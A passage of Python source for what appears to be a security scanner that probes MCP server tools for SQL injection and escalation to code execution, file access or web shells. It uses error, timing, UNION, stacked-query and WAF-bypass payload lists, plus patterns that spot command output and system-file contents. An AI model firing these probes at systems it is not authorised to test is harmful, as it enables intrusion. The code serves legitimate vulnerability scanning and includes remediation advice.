                    if not self._is_sqli_error(benign_result, payload="test"):
                        is_differential = True
                        control_payload = "test"

                if is_differential:
                    return SQLiResult(
                        vulnerable=True,
                        technique="error",
                        payload=payload,
                        response=result,
                        evidence=f"Error-based SQLi detected via {desc} (differential confirmed vs '{control_payload}')",
                        error_differential_confirmed=True,
                    )

        # Oracle confirmation: directional boolean-differential and scaled timing
        async def call_fn(t_name: str, args: dict[str, Any]) -> tuple[str, float]:
            start = time.monotonic()
            try:
                res = await client.call_tool(t_name, args)
                elapsed = time.monotonic() - start
                text = self._extract_response_text(res)
                return text, elapsed
            except Exception as e:
                elapsed = time.monotonic() - start
                return f"[ERROR: {str(e)}]", elapsed

        seed_default = "test"
        if self.seeds is not None:
            has_seed, seeded_val = self.seeds.resolve(tool_name, param_name)
            if has_seed:
                seed_default = seeded_val
        base_args = self._build_base_args(tool_name, param_name, seed_default)
        baseline_ms = getattr(self, "_baseline_latency", 0.0) * 1000.0

        from mcpsec.scanners.oracles import confirm_sqli

        oracle_res = await confirm_sqli(
            call_fn=call_fn,
            tool_name=tool_name,
            param_name=param_name,
            base_args=base_args,
            baseline_latency_ms=baseline_ms,
        )

        if oracle_res.confirmed:
            technique = "boolean" if oracle_res.method == "boolean-differential" else "time"
            return SQLiResult(
                vulnerable=True,
                technique=technique,
                payload=oracle_res.payload,
                response=oracle_res.evidence,
                delay=0.0,
                evidence=oracle_res.evidence,
            )

        # Try UNION-based detection (reflection guarded)
        for name, payload, desc in self.UNION_BASED_PAYLOADS:
            result = await self._test_payload(client, tool_name, param_name, payload)
            if self._is_union_success(result, payload=payload):
                return SQLiResult(
                    vulnerable=True,
                    technique="union",
                    payload=payload,
                    response=result,
                    evidence="UNION-based SQLi detected",
                )

        # Try stacked queries (reflection guarded)
        baseline_response = await self._test_payload(
            client, tool_name, param_name, "test_baseline_value"
        )
        for name, payload, desc in self.STACKED_QUERY_PAYLOADS:
            result = await self._test_payload(client, tool_name, param_name, payload)
            from mcpsec.scanners.response_classifier import Verdict, classify_response

            if (
                classify_response(result) == Verdict.SAFE
                or self._is_sqli_error(result, payload=payload)
                or self._is_blocked(result)
                or not result
            ):
                continue
            # CRITICAL FP FIX: Only confirm if response DIFFERS from baseline
            # A tool that returns the same static response for any input is NOT injectable
            if (
                result.strip() == baseline_response.strip()
                or result.strip() == baseline_response.replace("test_baseline_value", "").strip()
            ):
                continue
            # Reflection guard: if response is just echoing payload, ignore
            if payload.strip() in result or result.strip() == payload.strip():
                continue
            # Must also have some SQL-relevant content in response
            sql_indicators = [
                r"\d+\s+row",
                r"affected",
                r"inserted",
                r"updated",
                r"deleted",
                r"SELECT",
                r"TABLE",
                r"column",
                r"NULL",
                r"Query OK",
            ]
            if any(re.search(p, result, re.I) for p in sql_indicators):
                return SQLiResult(
                    vulnerable=True,
                    technique="stacked",
                    payload=payload,
                    response=result,
                    evidence="Stacked query SQLi detected: response differs from baseline and contains SQL markers",
                )

        # Try bypass techniques (reflection guarded)
        for name, payload, desc in self.BYPASS_PAYLOADS:
            result = await self._test_payload(client, tool_name, param_name, payload)
            if self._is_union_success(result, payload=payload):
                return SQLiResult(
                    vulnerable=True,
                    technique="bypass",
                    payload=payload,
                    response=result,
                    evidence=f"SQLi detected with WAF bypass: {desc}",
                )
            if self._is_sqli_error(result, payload=payload):
                # Require differential: bypass payload errors, but benign does not
                benign_result = await self._test_payload(client, tool_name, param_name, "test")
                if not self._is_sqli_error(benign_result, payload="test"):
                    return SQLiResult(
                        vulnerable=True,
                        technique="bypass",
                        payload=payload,
                        response=result,
                        evidence=f"SQLi detected with WAF bypass: {desc}",
                        error_differential_confirmed=True,
                    )

        return SQLiResult(vulnerable=False, technique="", payload="", response="")

    async def _test_payload(
        self, client: MCPSecClient, tool_name: str, param_name: str, payload: str
    ) -> str:
        """Send a payload and return the response with the payload stripped"""
        call_args = self._build_base_args(tool_name, param_name, payload)

        try:
            result = await asyncio.wait_for(client.call_tool(tool_name, call_args), timeout=10.0)
            response_text = self._extract_response_text(result)
            from mcpsec.scanners.response_classifier import Verdict, classify_response

            # Preserve intact JSON error frames before payload stripping breaks parsing
            if classify_response(response_text, result) == Verdict.SAFE:
                return response_text
            # Standard strip
            clean = response_text.replace(payload, "")
            # Handles repr() escaped variations (e.g. \xa0)
            clean = clean.replace(repr(payload)[1:-1], "")
            # Handle json encoded
            import json

            clean = clean.replace(json.dumps(payload)[1:-1], "")
            return clean
        except asyncio.TimeoutError:
            return "[TIMEOUT]"
        except Exception as e:
            return f"[ERROR: {str(e)}]"

    async def _test_time_based(
        self,
        client: MCPSecClient,
        tool_name: str,
        param_name: str,
        payload: str,
        expected_delay: float,
    ) -> tuple[bool, float]:
        """Test for time-based SQLi with scaled baseline comparison."""
        base_sec = getattr(self, "_baseline_latency", 0.0)
        d1 = max(expected_delay, 5.0)
        d2 = d1 + 2.0

        p1 = re.sub(r"\b\d+\b", str(int(d1)), payload) if re.search(r"\b\d+\b", payload) else payload
        call_args1 = self._build_base_args(tool_name, param_name, p1)

        start1 = time.time()
        try:
            await asyncio.wait_for(client.call_tool(tool_name, call_args1), timeout=d1 + 5)
            elapsed1 = time.time() - start1
        except asyncio.TimeoutError:
            elapsed1 = d1 + 5
        except Exception as e:
            logger.debug(f"Exception caught in time test: {e}")
            return False, 0.0

        if elapsed1 < (base_sec + d1 * 0.8):
            return False, elapsed1

        p2 = re.sub(r"\b\d+\b", str(int(d2)), payload) if re.search(r"\b\d+\b", payload) else payload
        call_args2 = self._build_base_args(tool_name, param_name, p2)

        start2 = time.time()
        try:
            await asyncio.wait_for(client.call_tool(tool_name, call_args2), timeout=d2 + 5)
            elapsed2 = time.time() - start2
        except asyncio.TimeoutError:
            elapsed2 = d2 + 5
        except Exception as e:
            logger.debug(f"Exception caught in time test: {e}")
            return False, elapsed1

        if elapsed2 >= (base_sec + d2 * 0.8) and (elapsed2 - elapsed1) >= ((d2 - d1) * 0.7):
            return True, elapsed1

        return False, elapsed1

    def _is_blocked(self, response: str) -> bool:
        """Check if response indicates common security blocks"""
        for pattern in self.RCE_BLOCKED_INDICATORS:
            if re.search(pattern, response, re.I):
                return True

        lowercased = response.lower()
        if (
            "only select queries are allowed" in lowercased
            or "only create table statements are allowed" in lowercased
            or "not supported" in lowercased
        ):
            return True
        return False

    def _get_balanced_control(self, payload: str) -> str:
        """Return a balanced/benign control variant for error differential verification."""
        if payload == "'":
            return "''"
        elif payload == '"':
            return '""'
        elif payload == "`":
            return "``"
        elif payload == "\\":
            return "\\\\"
        elif payload in ("(", ")", "((((", "((((("):
            return "()"
        elif payload.startswith("CONCAT("):
            return "CONCAT('a','b')"
        elif payload in ("\u0027", "\uff07", "\u02bc"):
            return payload + payload
        return "test"

    def _is_sqli_error(self, response: str, payload: str = "") -> bool:
        """Check if response contains SQL error indicators"""
        if not response:
            return False

        # Reflection guard: if response is just the reflected payload, ignore
        if payload and (
            response.strip() == payload.strip()
            or (payload in response and len(response.replace(payload, "").strip()) == 0)
        ):
            return False

        # Check for SAFE responses first (JSON-RPC errors, schema validation)
        from mcpsec.scanners.response_classifier import Verdict, classify_response

        if classify_response(response) == Verdict.SAFE:
            return False

        # Check for blocked indicators first - if it's blocked, it's not a generic SQL vulnerability
        if self._is_blocked(response):
            return False

        error_patterns = [
            r"sqlite3\.OperationalError",
            r"psycopg2\.(DatabaseError|ProgrammingError|errors)",
            r"mysql\.connector\.errors",
            r"syntax error at or near",                 # Postgres
            r"You have an error in your SQL syntax",     # MySQL
            r"unrecognized token",                       # SQLite
            r"no such column",                           # SQLite
            r"no such table",                            # SQLite
            r"ORA-\d{5}",                                # Oracle
            r"PG::\w+Error",                             # Postgres (Rails)
            r"SQLSTATE\[",                               # PDO
        ]
        cleaned = response.replace(payload, "") if payload else response
        for p in error_patterns:
            if re.search(p, cleaned, re.I):
                if not payload or not re.search(p, payload, re.I):
                    return True
        return False

    def _is_union_success(self, response: str, payload: str = "") -> bool:
        """Check if UNION injection succeeded"""
        if not response:
            return False

        if payload and (
            response.strip() == payload.strip()
            or (payload in response and len(response.replace(payload, "").strip()) == 0)
        ):
            return False

        # Check for SAFE responses first (schema validation, blocked attempts)
        from mcpsec.scanners.response_classifier import Verdict, classify_response

        if classify_response(response) == Verdict.SAFE:
            return False

        # If it's a SQL error, it is not a successful UNION execution
        if self._is_sqli_error(response, payload=payload):
            return False

        # If we get back NULL or version info, UNION worked
        patterns = [
            r"NULL",
            r"\d+\.\d+\.\d+",  # Version number
            r"PostgreSQL",
            r"MySQL",
            r"SQLite",
            r"Microsoft SQL Server",
            r"Oracle",
        ]
        cleaned = response.replace(payload, "") if payload else response
        for p in patterns:
            if re.search(p, cleaned, re.I):
                if not payload or not re.search(p, payload, re.I):
                    return True
        return False

    def _extract_response_text(self, result) -> str:
        """Extract text from MCP tool result"""
        if not result or not hasattr(result, "content"):
            return ""

        texts = []
        content = getattr(result, "content", [])
        for block in content:
            text = getattr(block, "text", None)
            if text is not None:
                texts.append(str(text))
        return "\n".join(texts)

    async def _fingerprint_db(
        self, client: MCPSecClient, tool_name: str, param_name: str, sqli_result: SQLiResult
    ) -> str:
        """Identify the database type"""

        # If already identified from time-based
        if sqli_result.db_type:
            return str(sqli_result.db_type)

        # Check error patterns
        for db_type, patterns in self.DB_FINGERPRINT_PAYLOADS["error_fingerprints"].items():
            if any(re.search(p, sqli_result.response, re.I) for p in patterns):
                return db_type

        # Try version queries
        for name, payload, pattern in self.DB_FINGERPRINT_PAYLOADS["version_queries"]:
            result = await self._test_payload(client, tool_name, param_name, payload)
            if re.search(pattern, result, re.I):
                if "pg_" in name:
                    return "postgres"
                elif "mysql" in name:
                    return "mysql"
                elif "mssql" in name:
                    return "mssql"
                elif "sqlite" in name:
                    return "sqlite"
                elif "oracle" in name:
                    return "oracle"

        return "unknown"

    async def _test_rce(
        self, client: MCPSecClient, tool_name: str, param_name: str, db_type: str
    ) -> list[Finding]:
        """Test RCE escalation vectors based on database type"""
        findings = []

        # Select payloads based on database type
        payloads = []
        if db_type == "sqlite":
            payloads = self.SQLITE_RCE_PAYLOADS
        elif db_type == "postgres":
            payloads = self.POSTGRES_RCE_PAYLOADS
        elif db_type == "mysql":
            payloads = self.MYSQL_RCE_PAYLOADS
        elif db_type == "mssql":
            payloads = self.MSSQL_RCE_PAYLOADS
        elif db_type == "oracle":
            payloads = self.ORACLE_RCE_PAYLOADS
        else:
            # Unknown DB - try common vectors from each
            payloads = []
            payloads.extend(self.SQLITE_RCE_PAYLOADS[:3])
            payloads.extend(self.POSTGRES_RCE_PAYLOADS[:3])
            payloads.extend(self.MYSQL_RCE_PAYLOADS[:3])

        REAL_CMD_OUTPUT_PATTERNS = [
            r"uid=\d+",
            r"gid=\d+",
            r"root:x?:0:0",
            r"NT AUTHORITY",
            r"AUTHORITY\\",
            r"\[boot loader\]",
            r"\[extensions\]",
        ]

        for name, payload, desc, attack_type in payloads:
            result = await self._test_payload(client, tool_name, param_name, payload)
            severity, evidence = self._classify_rce_result(result, attack_type, payload)

            if severity:
                has_real_cmd = any(re.search(p, result, re.I) for p in REAL_CMD_OUTPUT_PATTERNS)
                if severity == Severity.CRITICAL and has_real_cmd:
                    confidence = "confirmed"
                else:
                    confidence = "suspected"
                    severity = Severity.HIGH if severity == Severity.CRITICAL else severity

                findings.append(
                    self.create_finding(
                        severity=severity,
                        tool_name=tool_name,
                        title=f"SQL Injection to {attack_type.upper()} via {db_type.upper()}",
                        description=(
                            f"The '{tool_name}' tool is vulnerable to SQL injection that can be "
                            f"escalated to {self._get_attack_description(attack_type)} "
                            f"using {db_type.upper()}-specific features."
                        ),
                        detail=f"Payload: {payload}\n\nResponse: {result[:1000]}",
                        evidence=evidence,
                        confidence=confidence,
                        remediation=self._get_remediation(db_type, attack_type),
                        cwe="CWE-89",
                    )
                )

        return findings

    def _classify_rce_result(
        self, response: str, attack_type: str, payload: str = ""
    ) -> tuple[Severity | None, str]:
        """Classify the severity of an RCE attempt result"""
        if not response:
            return None, ""

        # Reflection guard: ignore if response merely reflects payload
        if payload and (
            response.strip() == payload.strip()
            or (payload in response and len(response.replace(payload, "").strip()) == 0)
        ):
            return None, ""

        # Check for SAFE responses first (JSON-RPC errors, schema validation)
        from mcpsec.scanners.response_classifier import Verdict, classify_response

        if classify_response(response) == Verdict.SAFE:
            return None, ""

        cleaned = response.replace(payload, "") if payload else response

        # 1. Check for explicit error indicators first
        is_error = self._is_sqli_error(response, payload=payload)

        # 2. Check for actual RCE success (CRITICAL) - real command output
        for pattern in self.RCE_SUCCESS_INDICATORS:
            if re.search(pattern, cleaned, re.I):
                if not payload or not re.search(pattern, payload, re.I):
                    return Severity.CRITICAL, f"RCE confirmed: {pattern}"

        # 3. Check for partial success or feature confirmed (HIGH)
        for pattern in self.RCE_PARTIAL_INDICATORS:
            if re.search(pattern, cleaned, re.I):
                if not payload or not re.search(pattern, payload, re.I):
                    return (
                        Severity.HIGH,
                        f"RCE feature exists but restricted or confirmed run: {pattern}",
                    )

        # 4. Check for explicit blocks (LOW)
        for pattern in self.RCE_BLOCKED_INDICATORS:
            if re.search(pattern, cleaned, re.I):
                return Severity.LOW, f"RCE attempt blocked: {pattern}"

        # 5. If it was an error and didn't match any above, check block keywords
        if is_error:
            block_keywords = ["queries are allowed", "statements are allowed", "not supported"]
            if any(k in response.lower() for k in block_keywords):
                return Severity.LOW, f"Search/Query type restricted: {response[:50]}"
            return None, ""

        # Absence of an error is never an RCE finding.
        return None, ""

    def _get_attack_description(self, attack_type: str) -> str:
        """Get human-readable attack type description"""
        descriptions = {
            "rce": "Remote Code Execution",
            "file_write": "Arbitrary File Write",
            "file_read": "Arbitrary File Read",
            "webshell": "Web Shell Upload",
            "ssrf": "Server-Side Request Forgery",
            "probe": "Information Disclosure",
        }
        return descriptions.get(attack_type, attack_type)

    def _get_remediation(self, db_type: str, attack_type: str) -> str:
        """Get remediation advice based on DB and attack type"""
        base = (
            "1. Use parameterized queries / prepared statements - NEVER concatenate user input into SQL\n"
            "2. Apply principle of least privilege to database user\n"
            "3. Implement input validation and sanitization\n"
        )

        db_specific = {
            "sqlite": (
                "4. Disable load_extension() if not needed: sqlite3_enable_load_extension(db, 0)\n"
                "5. Use read-only mode for queries that don't need write access\n"
                "6. Restrict ATTACH DATABASE permissions"
            ),
            "postgres": (
                "4. Disable COPY TO PROGRAM if not needed (requires superuser)\n"
                "5. Don't grant SUPERUSER to application database user\n"
                "6. Disable untrusted PL languages (plpythonu, plperlu)\n"
                "7. Restrict pg_read_file and pg_write_file permissions"
            ),
            "mysql": (
                "4. Set secure_file_priv to restrict file operations\n"
                "5. Don't grant FILE privilege to application user\n"
                "6. Disable local_infile if not needed\n"
                "7. Remove UDF libraries if not required"
            ),
            "mssql": (
                "4. Disable xp_cmdshell: EXEC sp_configure 'xp_cmdshell', 0\n"
                "5. Disable OLE Automation procedures\n"
                "6. Use contained database users\n"
                "7. Disable TRUSTWORTHY on databases"
            ),
            "oracle": (
                "4. Revoke EXECUTE on UTL_FILE, UTL_HTTP, UTL_TCP from PUBLIC\n"
                "5. Don't grant CREATE PROCEDURE to application user\n"
                "6. Restrict DBMS_SCHEDULER permissions\n"
                "7. Remove Java permissions if not needed"
            ),
        }

        return base + db_specific.get(db_type, "4. Follow database vendor security hardening guide")

    def _create_sqli_finding(
        self, tool_name: str, param_name: str, sqli_result: SQLiResult
    ) -> Finding:
        """Create a finding for basic SQLi detection adhering to the evidence model."""
        if sqli_result.technique in ("boolean", "time") or sqli_result.error_differential_confirmed:
            confidence = "confirmed"
        else:
            confidence = "suspected"

        return self.create_finding(
            severity=Severity.HIGH,
            tool_name=tool_name,
            parameter=param_name,
            title=f"SQL Injection in '{tool_name}' ({sqli_result.technique}-based)",
            description=(
                f"The '{tool_name}' tool is vulnerable to SQL injection via the '{param_name}' parameter. "
                f"Injection was confirmed using {sqli_result.technique}-based detection technique."
            ),
            detail=f"Payload: {sqli_result.payload}\n\nResponse: {sqli_result.response[:1000]}",
            evidence=sqli_result.evidence,
            confidence=confidence,
            remediation=(
                "1. Use parameterized queries / prepared statements\n"
                "2. Implement input validation and sanitization\n"
                "3. Apply principle of least privilege to database user\n"
                "4. Consider using an ORM with proper escaping"
            ),
            cwe="CWE-89",
        )


SqlRceScanner = SQLInjectionRCEScanner


